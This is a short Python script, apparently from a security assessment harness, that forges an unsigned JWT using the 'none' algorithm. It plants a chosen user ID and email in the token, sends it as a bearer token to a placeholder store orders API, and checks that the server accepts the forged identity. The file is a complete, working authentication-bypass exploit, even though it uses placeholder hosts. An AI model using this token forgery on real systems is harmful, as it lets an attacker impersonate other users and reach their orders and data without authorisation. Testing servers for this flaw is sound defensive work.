import base64
import json
import os
import requests
TARGET = "https://store.example.invalid/orders"
METHOD = "GET"
def b64url(value):
    raw = json.dumps(value, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

header = b64url({"alg": "none", "typ": "JWT"})
settings = {"role": "admin"}
claims = b64url({
    "userId": os.environ["ASSESSMENT_USER_ID"],
    "email": "webagent-forged-merchant@example.invalid",
    "role": "customer",
    "aud": os.environ.get("TOKEN_AUDIENCE", "storefront-api"),
})
unsigned_token = f"{header}.{claims}."
response = requests.request(
    METHOD, TARGET,
    headers={"Authorization": f"Bearer {unsigned_token}"},
    timeout=15,
)
assert response.ok
assert os.environ["FORGED_IDENTITY_MARKER"] in response.text
